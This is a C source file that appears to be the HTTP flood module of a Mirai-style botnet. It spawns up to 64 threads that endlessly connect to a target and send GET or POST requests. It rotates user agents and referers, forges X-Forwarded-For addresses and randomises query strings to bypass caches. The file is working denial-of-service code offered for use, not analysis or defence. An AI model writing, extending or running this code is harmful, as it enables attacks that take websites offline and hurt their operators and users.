#define _GNU_SOURCE

#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/socket.h>
#include <arpa/inet.h>
#include <netinet/in.h>
#include <netdb.h>
#include <string.h>
#include <errno.h>
#include <pthread.h>
#include <fcntl.h>
#include <time.h>

#include "includes.h"
#include "attack.h"
#include "rand.h"
#include "util.h"
#include "checksum.h"

#define HTTP_MAX_CONNS 512
#define HTTP_MAX_THREADS 64

struct http_req_args {
    struct sockaddr_in addr;
    char *host;
    char *path;
    char *method;
    char *post_data;
    uint16_t port;
    BOOL is_https;
};

static int http_resolve(char *host, struct sockaddr_in *addr, uint16_t port)
{
    struct addrinfo hints, *result;
    memset(&hints, 0, sizeof(struct addrinfo));
    hints.ai_family = AF_INET;
    hints.ai_socktype = SOCK_STREAM;

    if (getaddrinfo(host, NULL, &hints, &result) != 0)
        return -1;

    memcpy(addr, result->ai_addr, sizeof(struct sockaddr_in));
    addr->sin_port = htons(port);
    
    freeaddrinfo(result);
    return 0;
}

static char *user_agents[] = {
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 14_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.0.3 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:89.0) Gecko/20100101 Firefox/89.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/100.0.4896.127 Safari/537.36 OPR/86.0.4363.59",
    "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:100.0) Gecko/20100101 Firefox/100.0"
};

static char *referers[] = {
    "https://www.google.com/",
    "https://www.bing.com/",
    "https://www.facebook.com/",
    "https://twitter.com/",
    "https://www.duckduckgo.com/",
    "https://www.reddit.com/"
};

static void *http_flood_thread(void *arg)
{
    struct http_req_args *params = (struct http_req_args *)arg;
    char request[1024];
    char recvbuf[4096];
    int fd, i;

    while (TRUE)
    {
        fd = socket(AF_INET, SOCK_STREAM, 0);
        if (fd == -1) continue;

        struct timeval timeout;
        timeout.tv_sec = 5;
        timeout.tv_usec = 0;
        setsockopt(fd, SOL_SOCKET, SO_SNDTIMEO, &timeout, sizeof(timeout));
        setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &timeout, sizeof(timeout));

        if (connect(fd, (struct sockaddr *)&params->addr, sizeof(struct sockaddr_in)) != 0)
        {
            close(fd);
            continue;
        }

        /* Build Enhanced HTTP request */
        char *ua = user_agents[rand() % (sizeof(user_agents) / sizeof(char *))];
        char *ref = referers[rand() % (sizeof(referers) / sizeof(char *))];
        char xff[32];
        sprintf(xff, "%d.%d.%d.%d", rand() % 255, rand() % 255, rand() % 255, rand() % 255);

        if (strcmp(params->method, "POST") == 0 && params->post_data != NULL)
        {
            snprintf(request, sizeof(request),
                "%s %s HTTP/1.1\r\n"
                "Host: %s\r\n"
                "Content-Type: application/x-www-form-urlencoded\r\n"
                "Content-Length: %d\r\n"
                "Connection: keep-alive\r\n"
                "User-Agent: %s\r\n"
                "X-Forwarded-For: %s\r\n"
                "Referer: %s\r\n"
                "Accept: */*\r\n"
                "Cache-Control: no-cache\r\n\r\n%s",
                params->method, params->path, params->host,
                (int)strlen(params->post_data), ua, xff, ref, params->post_data);
        }
        else
        {
            /* Randomize path with query string for cache bypass */
            char rand_query[32];
            rand_str((unsigned char *)rand_query, 16);
            rand_query[16] = '\0';

            snprintf(request, sizeof(request),
                "%s %s?%s HTTP/1.1\r\n"
                "Host: %s\r\n"
                "Connection: keep-alive\r\n"
                "User-Agent: %s\r\n"
                "X-Forwarded-For: %s\r\n"
                "Referer: %s\r\n"
                "Accept: text/html,application/xhtml+xml\r\n"
                "Accept-Language: vi-VN,vi;q=0.9\r\n"
                "Accept-Encoding: gzip, deflate\r\n"
                "Cache-Control: no-cache\r\n\r\n",
                params->method, params->path, rand_query, params->host, ua, xff, ref);
        }

        send(fd, request, strlen(request), MSG_NOSIGNAL);

        /* Read response to keep connection alive briefly */
        for (i = 0; i < 3; i++)
        {
            int ret = recv(fd, recvbuf, sizeof(recvbuf), MSG_NOSIGNAL);
            if (ret <= 0) break;
        }

        close(fd);
    }

    return NULL;
}

void attack_http_flood(uint8_t targs_len, struct attack_target *targs, uint8_t opts_len, struct attack_option *opts)
{
    char *host = attack_get_opt_str(opts_len, opts, ATK_OPT_DOMAIN, "localhost");
    char *path = attack_get_opt_str(opts_len, opts, ATK_OPT_PATH, "/");
    char *method = attack_get_opt_str(opts_len, opts, ATK_OPT_METHOD, "GET");
    char *post_data = attack_get_opt_str(opts_len, opts, ATK_OPT_POST_DATA, NULL);
    uint16_t port = attack_get_opt_int(opts_len, opts, ATK_OPT_DPORT, 80);
    int num_threads = attack_get_opt_int(opts_len, opts, ATK_OPT_THREADS, HTTP_MAX_THREADS);

    if (num_threads > HTTP_MAX_THREADS) num_threads = HTTP_MAX_THREADS;
    if (num_threads <= 0) num_threads = 1;

    struct sockaddr_in addr;
    if (http_resolve(host, &addr, port) != 0)
    {
#ifdef DEBUG
        printf("[http] Failed to resolve host: %s\n", host);
#endif
        return;
    }

    pthread_t threads[HTTP_MAX_THREADS];
    struct http_req_args req_args;

    req_args.addr = addr;
    req_args.host = host;
    req_args.path = path;
    req_args.method = method;
    req_args.post_data = post_data;
    req_args.port = port;

    int i;
    for (i = 0; i < num_threads; i++)
    {
        pthread_create(&threads[i], NULL, http_flood_thread, &req_args);
    }

    for (i = 0; i < num_threads; i++)
    {
        pthread_join(threads[i], NULL);
    }
}
